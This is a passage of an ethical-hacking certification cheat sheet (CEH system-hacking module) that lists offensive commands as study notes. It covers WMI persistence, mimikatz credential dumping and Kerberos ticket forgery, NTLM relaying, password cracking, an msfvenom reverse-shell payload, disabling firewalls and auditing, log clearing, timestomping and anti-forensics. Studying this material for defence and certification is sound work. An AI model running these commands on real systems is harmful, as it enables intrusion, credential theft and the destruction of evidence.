dir \\10.10.1.22\c$
```

### 10.4 WMI Event Subscription Persistence
```cmd
wmic /NAMESPACE:"\\root\subscription" PATH CommandLineEventConsumer CREATE Name="EthicalHacker", ExecutablePath="C:\Windows\System32\ethicalhacker.exe", CommandLineTemplate="C:\Windows\System32\ethicalhacker.exe"
wmic /NAMESPACE:"\\root\subscription" PATH __FilterToConsumerBinding CREATE Filter="__EventFilter.Name=\"EthicalHacker\"", Consumer="CommandLineEventConsumer.Name=\"EthicalHacker\""
```

**Wmi-Persistence:**
```powershell
Install-Persistence -Trigger Startup -Payload "c:\windows\system32\ethicalhacker.exe"
```

**PowerLurk:**
```powershell
Import-Module .\PowerLurk.ps1
Get-WmiEvent
Register-MaliciousWmiEvent -EventName Logonlog -PermanentCommand "ethicalhacker.exe" -Trigger UserLogon -Username any
```

### 10.5 Overpass-the-Hash (OPtH)
```bash
privilege::debug
sekurlsa::ekeys
```
Obtains AES128, NTLM (RC4), AES256 keys for Kerberos TGT.

### 10.6 Linux Post-Exploitation Commands

**File-system:**
```bash
find / -perm -3000 -ls 2>/dev/null              # SUID binaries
find / -path /sys -prune -o -path /proc -prune -o -type f -perm -o=w -ls 2>/dev/null   # world-writable files
find / -path /sys -prune -o -path /proc -prune -o -type d -perm -o=w -ls 2>/dev/null   # world-writable dirs
find / -name "*.txt" -ls 2>/dev/null            # .txt files
sudo -l                                         # permitted/forbidden commands
openssl s_client -connect [hostname]:[port] -showcerts   # cert details
keytool -list -v -keystore keystore.jks         # keystore contents
```

**Information-gathering:**
```bash
ps -ef                              # processes with PID
mount                               # filesystems
route -n                            # host/network numeric
/sbin/ifconfig -a                   # network config
cat /etc/crontab                    # cron jobs
ls -la /etc/cron.d                  # cron.d contents
cat /etc/exports                    # NFS exports
cat /etc/redhat* /etc/debian* /etc/*release   # OS version
ls /etc/rc*                         # boot services
egrep -e '/bin/(ba)?sh' /etc/passwd # users with shell
cat ~/.ssh/                         # SSH details
```

### 10.7 Windows Post-Exploitation Commands

**File-system:**
```cmd
dir /a:h                                    # hidden directories
findstr /E ".txt" > txt.txt                 # text files
findstr /E ".log" > log.txt                 # log files
findstr /E ".doc" > doc.txt                 # documents
```

**Hash computing:**
```powershell
Get-FileHash [file] -a md5
Get-FileHash [file] -a sha1
Get-FileHash [file]                         # SHA-256 default
```

**Registry:**
```cmd
reg query HKEY_LOCAL_MACHINE\f\credential /t REG_SZ /s > hklm_password.txt
reg query HKEY_LOCAL_MACHINE\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated > reg_always.txt
reg query HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Uninstall >> ListofInstalledPrograms.txt
```

**Scheduler:**
```cmd
schtasks /query /fo LIST /v > schtasks.txt
tasklist /SVC > tasklist.txt
```

**WMIC:**
```cmd
wmic os where Primary='TRUE' reboot
wmic service get name,displayname,pathname,startmode > wmic_service.txt
wmic /node:"" product get name,version,vendor
wmic cpu get
wmic useraccount get name,sid
```

**Net:**
```cmd
net config rdr
net computer \\computername /add
net view
net view \\host
net share
```

**Network:**
```cmd
route print or netstat -r
arp -a
ipconfig /all
getmac
```

**Service:**
```cmd
sc queryex type=service state=all
sc queryex type=service state=all | find /i "Name of the service: myService"
net start / net stop
netsh firewall show state
netsh firewall show config
netsh advfirewall set currentprofile state off
netsh advfirewall set allprofiles state off
```

**Remote execution:**
```cmd
wmic /node:[IP] /user:administrator /password:$PASSWORD bios get serialnumber
taskkill.exe /S [IP] /U domain\username /F /FI "eset"
tasklist.exe /S [IP] /U domain\username
tasklist.exe /S [IP] /U domain\username /FI "USERNAME eq NT AUTHORITY\SYSTEM" /FI "STATUS eq running"
```

**Sysinternals:**
```cmd
psexec -i \\[RemoteSystem] cmd
psexec -i \\[RemoteSystem] -c file.exe
psexec -i -d -s c:\windows\regedit.exe
psexec -i \\[RemoteSystem] ipconfig /all
```

**Authenticated WMI Exec via PowerShell (Metasploit):**
```bash
msf > use exploit/windows/local/ps_wmi_exec
msf exploit(windows/local/ps_wmi_exec) > show targets
msf exploit(windows/local/ps_wmi_exec) > show options
msf exploit(windows/local/ps_wmi_exec) > show payloads
msf exploit(windows/local/ps_wmi_exec) > show evasion
```

---

## 11. COVERING TRACKS

### 11.1 Techniques
- Disabling Auditing
- Clearing Logs
- Manipulating Logs
- Covering Tracks on Network (reverse HTTP, ICMP tunnels, DNS tunneling, TCP parameters)
- Covering Tracks on OS (NTFS streams)
- Deleting Files (Cipher.exe)
- Disabling Windows Functionality
- Hiding Artifacts

### 11.2 Disabling Auditing — Auditpol
```cmd
auditpol /set /category:"system","account logon" /success:enable /failure:enable
auditpol /set /category:"system","account logon" /success:disable /failure:disable
auditpol /get /category:*
```

### 11.3 Clearing Logs
**Clear_Event_Viewer_Logs.bat** (tenforums.com)

**Meterpreter:**
```
clearev
```

**PowerShell:**
```powershell
Clear-EventLog "Windows PowerShell"
Clear-EventLog -LogName ODiag, OSession -ComputerName localhost, Server02
Clear-EventLog -LogName application, system -confirm
```

**wevtutil:**
```cmd
wevtutil el                                    # list logs
wevtutil cl <log_name>                         # clear log (system, application, security)
```

**Manual Windows:** Event Viewer → delete entries.
**Manual Linux:** /var/log/[filename.log] → delete entries.

### 11.4 Clearing Online Tracks
Private browsing, delete history, disable stored history, delete private data, clear cookies/cache on exit, delete downloads, disable password manager, remove MRU, clear toolbar data, turn off AutoComplete.

**Windows DNS:** `ipconfig /displaydns` → `ipconfig /flushdns`
**macOS DNS:** `sudo killall -INFO mDNSResponder`

### 11.5 Covering BASH Shell Tracks
```bash
export HISTSIZE=0              # disable history
history -c                     # clear history
history -w                     # write current history
cat /dev/null > ~/.bash_history && history -c && exit   # complete clear
shred ~/.bash_history          # shred history
shred ~/.bash_history && cat /dev/null > ~/.bash_history && history -c && exit   # full shred
```

### 11.6 Covering Tracks on Network
- **Reverse HTTP Shells:** Victim acts as web client; attacker as web server; normal HTTP traffic.
- **Reverse ICMP Tunnels:** Encapsulate TCP payload in ICMP echo/reply; bypass firewall.
- **DNS Tunneling:** Encode data in DNS queries/replies; backchannel for exfiltration.
- **TCP Parameters:** Hide data in IP Identification, TCP Acknowledgement, TCP Initial Sequence Number.

### 11.7 Covering Tracks on OS

**Windows (NTFS ADS):**
```cmd
type C:\SecretFile.txt > C:\LegitFile.txt:SecretFile.txt
more < C:\SecretFile.txt
```

**Timestomp (Windows):**
```cmd
timestomp file_name.doc -z "[Date] [time]"
powershell -Command "(Get-Item $File_name).LastWriteTime = $(Get-Date).AddHours(-10)"
```

**Linux/UNIX:**
```bash
mv MaliciousFile.txt .MaliciousFile.txt      # hide with dot prefix
mkdir .HiddenMaliciousFiles
touch .MaliciousFile.txt
ls -a or ls -al                              # view hidden
touch -a -d '[date] [time]' $File_name       # modify access time
touch -m -d '[date] [time]' $File_name       # modify modification time
export HISTSIZE=0                            # disable bash history
```

### 11.8 Delete Files using Cipher.exe
```cmd
cipher /w:[drive letter]:\\[folder name]     # overwrite deleted files in folder
cipher /w:[drive letter]                     # overwrite all deleted files on drive
```
Overwrites with 0x00, 0xFF, then random numbers.

### 11.9 Disable Windows Functionality

**Disable Last Access Timestamp:**
```cmd
fsutil behavior set disablelastaccess 1
```

**Disable Hibernation (Registry):** HKLM\SYSTEM\CurrentControlSet\Control\Power → HibernateEnabledDefault = 0
**Disable Hibernation (CMD):** `powercfg.exe /hibernate off`

**Disable Virtual Memory (Paging File):** Control Panel → System → Advanced → Performance → Virtual Memory → No paging file.

**Disable System Restore Points:** Control Panel → System → System protection → Disable system protection.

**Disable Thumbnail Cache:** gpedit.msc → User Configuration → Admin Templates → Windows Components → File Explorer → Turn off caching of thumbnails → Enabled.

**Disable Prefetch/Superfetch:** services.msc → SysMain → Startup type: Disabled.

**Delete Windows Activity History:** Settings → Privacy & security → Activity history → Clear.

**Delete Incognito History (Windows):** `ipconfig /displaydns` → `ipconfig /flushdns`
**Delete Incognito History (macOS):** `sudo killall -INFO mDNSResponder`

### 11.10 Hiding Artifacts

**Windows:**
```cmd
attrib +h +s +r [FolderName]          # hide file/folder
net user [UserName] /add               # create user
net user [UserName] /active:yes        # activate
net user [UserName] /active:no         # hide/deactivate
```
Registry: HKLM\Software\Microsoft\WindowsNT\CurrentVersion\Winlogon → hidden keys.

**Linux:**
```bash
mv MaliciousFile.txt .MaliciousFile.txt
mkdir .HiddenMaliciousFiles
touch .MaliciousFile.txt
```

**macOS:**
```bash
defaults write com.apple.finder AppleShowAllFiles FALSE
killall Finder
chflags hidden [filename]
```

### 11.11 Anti-forensics Techniques
- Data/file deletion
- Password protection/encryption
- Steganography
- Data hiding in filesystem structures ($BadClus, HPA, DPA, slack space)
- Trail obfuscation (log tampering, false headers, timestamp mods, file-header mods; Timestomp, Transmogrify)
- Artifact wiping (BCWipe, Total WipeOut, DriveScrubber, Disk Wipe, KillDisk, R-Wipe & Clean, BitRaser, Blancco)
- Overwriting data/metadata
- Program packers (UPX, PECompact, BurnEye, Exe Stealth Packer, Smart Packer Pro)
- Minimizing footprints (stolen identities, VMs, cloud, crypto, Live USB)
- Access anonymization (proxies, Tor, traffic padding)

### 11.12 Track-Covering Tools
CCleaner, DBAN, Privacy Eraser Free, Wipe, BleachBit, east-tec Eraser.

---

## 12. QUICK REFERENCE CHEAT SHEET — KEY COMMANDS

### Password Hash Extraction & Cracking
```bash
pwdump7
wget https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt
john --wordlist=rockyou.txt --rules --stdout > wordlist.txt
john --rules --wordlist=wordlist.txt --format=NT hashes.txt
john --show hashes.txt
hashcat -a 3 -m 0 hashes.txt ?l?l?l?d?d?d
hydra -L users.txt -P passwords.txt ftp://target/
```

### Kerberos Attacks
```bash
GetNPUsers.py -dc-ip [DC] [domain]/[user]
Rubeus kerberoasting
mimikatz "lsadump::dcsync /domain:[domain] /user:krbtgt"
mimikatz "kerberos::golden /domain:[domain] /sid:[SID] /rc4:[hash] /id:[id] /user:[user]"
mimikatz "misc::skeleton"
mimikatz "sekurlsa::ekeys"          # Overpass-the-Hash
mimikatz "privilege::debug" "sekurlsa::logonpasswords"
```

### Pass-the-Hash / Relay
```bash
./Responder -I eth0
impacket-ntlmrelayx.py -of dump.txt -tf targets.txt -smb2support
mimikatz "lsadump::dcsync /domain:[domain] /user:Administrator"
```

### Buffer Overflow (Windows)
```bash
nc -nv [IP] [Port]
generic_send_tcp [IP] [Port] script SKIPVAR SKIPSTR
pattern_create.rb -l 10400
pattern_offset.rb -l 10400 -q [EIP bytes]
!mona modules
!mona find -s "\xff\xe4" -m module.dll
nasm_shell.rb
msfvenom -p windows/shell_reverse_tcp LHOST=[IP] LPORT=[Port] -f c -a x86 -b "\x00"
nc -nvlp 4444
```

### Privilege Escalation (Linux)
```bash
find / -perm -u=s -type f 2>/dev/null
find / -perm -g=s -type f 2>/dev/null
cat /etc/issue; uname -a; cat /proc/version
sudo -l
crontab -l; crontab -e
```

### Privilege Escalation (Windows)
```cmd
net user [User] /add
net user [User] /active:yes
net group "Domain Admins" [User] /add /domain
psgetsid \\computer
getsystem
```

### Persistence
```cmd
# Sticky Keys via Metasploit: use post/windows/modules/sticky_keys
# WMI event subscription
wmic /NAMESPACE:"\\root\subscription" PATH CommandLineEventConsumer CREATE ...
Install-Persistence -Trigger Startup -Payload "C:\Windows\System32\payload.exe"
```

### Covering Tracks
```cmd
auditpol /set /category:"system","account logon" /success:disable /failure:disable
clearev                       # Meterpreter
Clear-EventLog "Windows PowerShell"
wevtutil cl security
cipher /w:C:\
fsutil behavior set disablelastaccess 1
powercfg.exe /hibernate off
attrib +h +s +r [Folder]
cat /dev/null > ~/.bash_history && history -c && exit
shred ~/.bash_history
ipconfig /flushdns
```

### Steganography
```bash
snow -p password -m "secret" -f cover.txt output.txt
zsteg image.png
```

---

*End of Cheat Sheet — CEH Module 06: System Hacking*
